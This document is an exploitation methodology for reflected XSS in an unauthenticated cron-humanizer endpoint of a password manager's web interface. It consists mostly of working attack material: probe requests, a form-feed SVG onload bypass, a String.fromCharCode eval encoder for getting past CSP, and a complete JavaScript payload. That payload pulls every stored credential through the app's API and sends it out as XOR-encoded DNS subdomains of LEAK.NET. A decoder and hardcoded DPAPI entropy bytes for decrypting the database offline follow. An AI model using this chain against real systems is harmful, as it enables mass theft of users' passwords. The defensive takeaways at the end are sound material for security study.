# Reflected XSS in Unauthenticated Endpoint: CSP Bypass via eval(String.fromCharCode) and DNS Credential Exfiltration

## Overview

Password manager web interfaces expose utility endpoints (cron humanizers) reflecting user input w/o sanitization, accessible w/o auth. CSP blocks external script load → `eval(String.fromCharCode(...))` bypasses. Injected code walks app's authenticated API, exfils credentials via DNS subdomains — channel bypassing strict CSP+CORS. Server binary may reveal hardcoded DPAPI entropy + AES keys → offline decryption of entire credential DB.

## Indicators of Vulnerability

- Endpoint accepts string param, reflects in HTML w/o encoding
- App CSP blocks `script-src` to external origins but doesn't block `unsafe-eval`
- App API endpoints same-origin-accessible from injected script context
- Server binary exposes classes named `Obfuscation`, `CryptoHelper` w/ hardcoded byte arrays

## Exploitation Methodology

1. **Locate unauth reflective endpoint.**
   ```bash
   curl "https://target.example.com:10001/framework/cron/action/humanize?cronString=0+0+1+/test+*+SAT+*"
   # Confirm "test" appears in HTML response body
   ```

2. **ID payload constraints** — spaces = field separators; quotes break cron; use `%0C` (form feed) or `String.fromCharCode`.

3. **Craft XSS trigger** — SVG `onload` w/ newline-encoded whitespace bypass:
   ```
   0+0+1+/<svg%0Conload=print()>+*+SAT+*
   ```

4. **Encode payload w/ String.fromCharCode:**
   ```python
   payload = "your_javascript_here"
   encoded = ",".join(str(ord(c)) for c in payload)
   # Wrap: eval(String.fromCharCode(<encoded>))
   ```

5. **Assemble weaponized URL:**
   ```
   https://target.example.com:10001/framework/cron/action/humanize?cronString=0+0+1+/<svg%0Conload=eval(String.fromCharCode(<ENCODED>))>+*+SAT+*
   ```

6. **Deliver to authenticated victim.**

7. **Collect exfiltrated DNS queries** at controlled domain (`LEAK.NET`).

8. **Decode credentials** — XOR each hex w/ key `'T'` (`0x54`):
   ```python
   def xor_decode(hex_str, key='T'):
       raw = bytes.fromhex(hex_str)
       key_bytes = key.encode()
       return ''.join(chr(b ^ key_bytes[i % len(key_bytes)]) for i, b in enumerate(raw))
   ```

9. **(Post-exploit) Extract hardcoded crypto keys from server binary:**
   ```bash
   # Decompile configuration DLL:
   # Look for DbConfigurationStore class with hardcoded byte array:
   #   byte[] additionalEntropy = { 0x9D, 0x38, 0x4A, 0xB6, 0x2D, 0x0E, 0x4E, 0x2F,
   #                                0x5A, 0x66, 0x44, 0x7B, 0x7A, 0x3E, 0x30, 0x69 };
   # Registry: HKLM\SOFTWARE\<Vendor>\<ProductName>\DatabaseConnectionString
   # Decompile main DLL — look for *Obfuscation* or *CryptoHelper* class
   ```

## Example Requests and Responses

### Probe (Unauth)

```http
GET /framework/cron/action/humanize?cronString=0+0+1+/PROBE_MARKER+*+SAT+* HTTP/1.1
Host: target.example.com:10001
```

```http
HTTP/1.1 200 OK
... PROBE_MARKER ...
<!-- Reflected verbatim — XSS confirmed -->
```

### XSS Trigger w/ SVG Newline Bypass

```http
GET /framework/cron/action/humanize?cronString=0+0+1+/<svg%0Conload=eval(String.fromCharCode(118,97,114,...))>+*+SAT+* HTTP/1.1
Host: target.example.com:10001
```

### Credential Harvesting Payload (Pre-encoding)

```javascript
var H='HTTPS://',U=H+'LOCALHOST:10001/WEBCLIENT/',M='MAIN/',C='CREDENTIAL';
var E=new TextEncoder(),Y=()=>E.encode('T');
var Q=(B)=>new Uint8Array(E.encode(unescape(encodeURIComponent(B))));
var T=(B)=>Array.from(Q(B).map((C,I)=>C^Y()[I%Y().length]),V=>`0${(V&0xFF).toString(16)}`.slice(-2)).join('');

fetch(U+M+'GETTREE').then(R=>R.json().then(F=>F.forEach(F=>
  fetch(U+C+'LISTGRID/SELECT?'+C+'GROUPID='+F.id,{method:'POST'}).then(R=>R.json()).then(D=>{
    D['Data'].forEach(K=>
      fetch(U+M+'COPYPASSWORDPOPUP?'+C+'ID='+K.Id).then(R=>R.json()).then(D=>{
        fetch(H+T(K.Username)+"."+T(D.response)+'.LEAK.NET')
      })
    )
  })
)));
```

### Hardcoded DPAPI Entropy (Post-exploit Pattern)

```csharp
// Decompiled from configuration assembly
byte[] additionalEntropy = { 0x9D, 0x38, 0x4A, 0xB6, 0x2D, 0x0E, 0x4E, 0x2F,
                              0x5A, 0x66, 0x44, 0x7B, 0x7A, 0x3E, 0x30, 0x69 };
// Used with ProtectedData.Unprotect() to decrypt DB connection string
```

## Key Takeaways

- `eval(String.fromCharCode(...))` bypasses CSP blocking external script load when `unsafe-eval` not explicitly blocked — always check.
- DNS exfil bypasses strict CSP+CORS entirely: `fetch('https://<data>.attacker.example.com')` triggers DNS lookup to attacker NS.
- Unauthenticated expression-parsing endpoints (cron, regex, template) = high-value XSS targets.
- Hardcoded symmetric keys (AES, DPAPI entropy) in compiled assemblies = catastrophic: single decompile decrypts every stored credential.
- Format constraints preventing spaces/quotes: SVG `onload` w/ form-feed (`%0C`), backtick template literals, `String.fromCharCode` = standard evasion primitives.
